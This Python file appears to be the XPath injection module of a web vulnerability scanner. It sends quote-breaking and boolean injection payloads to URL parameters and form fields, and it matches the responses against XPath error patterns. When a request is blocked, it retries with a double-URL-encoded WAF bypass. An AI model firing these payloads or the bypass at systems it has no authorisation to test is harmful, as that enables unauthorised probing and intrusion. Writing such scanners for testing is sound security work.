"""
XPath Injection Tester Module for Nyxel.

Tests URL parameters and form fields for XPath injection — unsanitized input
reaching an XPath query (an XML-backed login or search feature building
`//user[name='<input>']` style expressions), using the same two-tier
detection structure as sqli_scanner.py and ldap_injection_tester.py:

  1. Error-based: looks for XPath-library error/exception text (Java
     javax.xml.xpath / Saxon, .NET System.Xml.XPath, PHP DOMXPath, libxml)
     appearing in the response only after an injected payload, not before.
  2. Boolean-based: true/false predicate pairs anchored to the page's own
     baseline response, identical in spirit to sqli_scanner's boolean check
     (TRUE must look like baseline, FALSE must diverge from both) — XPath
     predicate syntax is close enough to SQL's that the same quote-breaking
     true/false pairs apply directly.

No time-based technique — XPath 1.0 has no standard sleep/delay function,
so there's no reliable timing signal to build a blind-time-based check on.
"""

import sys
import os
import re
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


XPATH_ERROR_PATTERNS = {
    "Java": [
        r"javax\.xml\.xpath\.xpathexpressionexception",
        r"javax\.xml\.transform\.transformerexception",
        r"net\.sf\.saxon\..*?xpathexception",
        r"com\.sun\.org\.apache\.xpath",
    ],
    ".NET": [
        r"system\.xml\.xpath\.xpathexception",
        r"ms\.internal\.xml\.xpath",
    ],
    "PHP/libxml": [
        r"domxpath::query\(\)",
        r"xmlxpatheval:\s*evaluation failed",
        r"invalid predicate",
        r"xpath\(\):\s*invalid",
    ],
    "Generic": [
        r"xpath syntax error",
        r"invalid xpath expression",
        r"unterminated string",
        r"unclosed string",
        # Found via a real OWASP Benchmark run: xalan/JDK's own XPathFactory
        # error message is "Error parsing XPath input: '...'" -- "error"
        # comes BEFORE "xpath" in that phrasing, so the original
        # r"xpath.*?error" pattern (which requires "xpath" first) never
        # matched it despite the response being an unambiguous XPath parse
        # error. Confirmed empirically: missed every real xpathi test case
        # in the benchmark subset until this was added.
        r"error parsing xpath",
        r"xpath.*?error|error.*?xpath",
    ],
}

# XPath predicate syntax is close enough to SQL's that quote-breaking error
# payloads reuse the same shape as sqli_scanner's ERROR_PAYLOADS.
ERROR_PAYLOADS = [
    "'",
    "\"",
    "' or '1'='1",
    "' or ''='",
    "x' and '1'='1",
    "')) or (('x'='x",
    "' or count(//*)>0 or '",
]

# (true_payload, false_payload) — same TRUE-tracks-baseline / FALSE-diverges
# anchoring as sqli_scanner.BOOLEAN_PAIRS, AND each pair is the same length
# (see ldap_injection_tester.BOOLEAN_PAIRS for why: an unequal-length pair on
# a page that merely reflects the raw input produces a response-length
# difference from the payload's own length, not from any backend evaluation).
BOOLEAN_PAIRS = [
    ("' or '1'='1", "' or '1'='2"),
    ("' and '1'='1", "' and '1'='2"),
    ("\" or \"1\"=\"1", "\" or \"1\"=\"2"),
    ("' or 'a'='a", "' or 'a'='b"),
]


class XPathInjectionTesterModule(BaseModule):
    """
    Module: XPath Injection Tester.
    Tests for error-based and boolean-based XPath injection.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("xpathi_timeout", 10)
        self.session = self.get_http_session()

    @property
    def display_name(self):
        return "XPath Injection Tester"

    def _detect_xpath_error(self, response_text):
        text_lower = response_text.lower()
        for lib, patterns in XPATH_ERROR_PATTERNS.items():
            for pattern in patterns:
                if re.search(pattern, text_lower):
                    return lib
        return None

    def _test_error_based(self, base_url, params, baseline_text=""):
        findings = []
        baseline_lib = self._detect_xpath_error(baseline_text) if baseline_text else None
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""
            for payload in ERROR_PAYLOADS:
                test_params = params.copy()
                test_params[param_name] = [original_value + payload]
                parsed = urlparse(base_url)
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                    if resp.status_code in (403, 406):
                        bypass_payload = self.apply_waf_bypass(original_value + payload, "double_url")
                        test_params[param_name] = [bypass_payload]
                        test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                        resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)

                    lib = self._detect_xpath_error(resp.text)
                    if lib and lib == baseline_lib:
                        continue
                    if lib:
                        finding = {
                            "type": "error_based",
                            "parameter": param_name,
                            "payload": payload,
                            "library": lib,
                            "url": test_url,
                        }
                        findings.append(finding)

                        req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                        self.log_poc_event(
                            "XPath_Injection", req_data,
                            f"Error-based XPath injection in param '{param_name}' — {lib} error detected",
                            severity="Critical"
                        )
                        break
                except requests.RequestException:
                    continue
        return findings

    def _test_boolean_based(self, base_url, params, baseline_len=0):
        findings = []
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""

            for true_payload, false_payload in BOOLEAN_PAIRS:
                true_params = params.copy()
                true_params[param_name] = [original_value + true_payload]
                parsed = urlparse(base_url)
                true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))

                false_params = params.copy()
                false_params[param_name] = [original_value + false_payload]
                false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))

                try:
                    true_resp = self.session.get(true_url, timeout=self.req_timeout, verify=False)
                    false_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)

                    if true_resp.status_code in (403, 406) or false_resp.status_code in (403, 406):
                        bypass_true = self.apply_waf_bypass(original_value + true_payload, "double_url")
                        bypass_false = self.apply_waf_bypass(original_value + false_payload, "double_url")
                        true_params[param_name] = [bypass_true]
                        false_params[param_name] = [bypass_false]
                        true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))
                        false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))
                        true_resp = self.session.get(true_url, timeout=self.req_timeout, verify=False)
                        false_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)

                    if true_resp.status_code != 200:
                        continue

                    true_len = len(true_resp.text)
                    false_len = len(false_resp.text)
                    true_vs_false_diff = abs(true_len - false_len)

                    if baseline_len > 0:
                        true_vs_baseline = abs(true_len - baseline_len)
                        false_vs_baseline = abs(false_len - baseline_len)
                        is_xpath_boolean = (
                            true_vs_false_diff >= 3
                            and true_vs_baseline <= max(5, baseline_len * 0.005)
                            and false_vs_baseline >= max(3, baseline_len * 0.001)
                        )
                    else:
                        is_xpath_boolean = true_vs_false_diff > 50

                    if is_xpath_boolean:
                        try:
                            confirm_resp = self.session.get(false_url, timeout=self.req_timeout, verify=False)
                            confirm_diverges = abs(len(confirm_resp.text) - baseline_len) >= max(3, baseline_len * 0.001)
                        except requests.RequestException:
                            confirm_diverges = False
                        if baseline_len > 0 and not confirm_diverges:
                            continue

                        finding = {
                            "type": "boolean_based",
                            "parameter": param_name,
                            "true_payload": true_payload,
                            "false_payload": false_payload,
                            "response_length_diff": true_vs_false_diff,
                        }
                        findings.append(finding)

                        req_data = {"url": true_url, "method": "GET", "headers": dict(self.session.headers)}
                        self.log_poc_event(
                            "XPath_Injection_Boolean", req_data,
                            f"Boolean-based XPath injection in param '{param_name}' — {true_vs_false_diff}B response diff",
                            severity="High"
                        )
                        break
                except requests.RequestException:
                    continue
        return findings

    def _test_forms(self, url):
        """Error-based XPath injection against every discovered <form>, submitting
        to the form's actual action/method (same approach as sqli_scanner's
        _test_post_forms)."""
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)

        for form in forms:
            action, method, base_data = form["action"], form["method"], form["base_data"]

            try:
                if method == "POST":
                    baseline_resp = self.session.post(action, data=base_data, timeout=self.req_timeout, verify=False)
                else:
                    baseline_resp = self.session.get(action, params=base_data, timeout=self.req_timeout, verify=False)
                baseline_lib = self._detect_xpath_error(baseline_resp.text)
            except requests.RequestException:
                baseline_lib = None

            for field in form["testable_fields"]:
                for payload in ERROR_PAYLOADS:
                    form_data = base_data.copy()
                    form_data[field] = form_data.get(field, "") + payload
                    try:
                        if method == "POST":
                            resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                        else:
                            resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                        lib = self._detect_xpath_error(resp.text)
                        if lib and lib == baseline_lib:
                            continue
                        if lib:
                            finding = {
                                "type": "error_based_form",
                                "field": field,
                                "payload": payload,
                                "library": lib,
                                "url": action,
                                "method": method,
                            }
                            findings.append(finding)

                            req_data = {
                                "url": action, "method": method,
                                "headers": {"Content-Type": "application/x-www-form-urlencoded"} if method == "POST" else {},
                                "data": form_data,
                            }
                            self.log_poc_event(
                                "XPath_Injection", req_data,
                                f"Error-based XPath injection in {method} form field '{field}' at {action} — {lib} error detected",
                                severity="Critical"
                            )
                            break
                    except requests.RequestException:
                        continue
        return findings

    def run(self):
        print(f"    [XPath Injection Tester] Starting XPath injection tests on {self.target}...")

        all_findings = {
            "error_based": [],
            "boolean_based": [],
            "error_based_forms": [],
            "summary": "",
        }

        urls_to_scan = [self.target]
        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)

        print(f"    [XPath Injection Tester] Derived {len(urls_to_scan)} endpoint(s) for xpathi testing.")

        for url in urls_to_scan:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)

            try:
                baseline_resp = self.session.get(url, timeout=self.req_timeout, verify=False)
                baseline_text = baseline_resp.text
                baseline_len = len(baseline_resp.text)
            except Exception:
                baseline_text = ""
                baseline_len = 0

            if params:
                all_findings["error_based"].extend(self._test_error_based(url, params, baseline_text=baseline_text))
                all_findings["boolean_based"].extend(self._test_boolean_based(url, params, baseline_len=baseline_len))

            all_findings["error_based_forms"].extend(self._test_forms(url))

        total = (len(all_findings["error_based"]) + len(all_findings["boolean_based"]) +
                 len(all_findings["error_based_forms"]))

        if total > 0:
            all_findings["summary"] = f"Found {total} potential XPath injection vulnerabilities"
            all_findings["vulnerable"] = True
        else:
            all_findings["summary"] = "No XPath injection vulnerabilities detected"
            all_findings["vulnerable"] = False

        self.session.close()
        self.results = all_findings
        return self.results
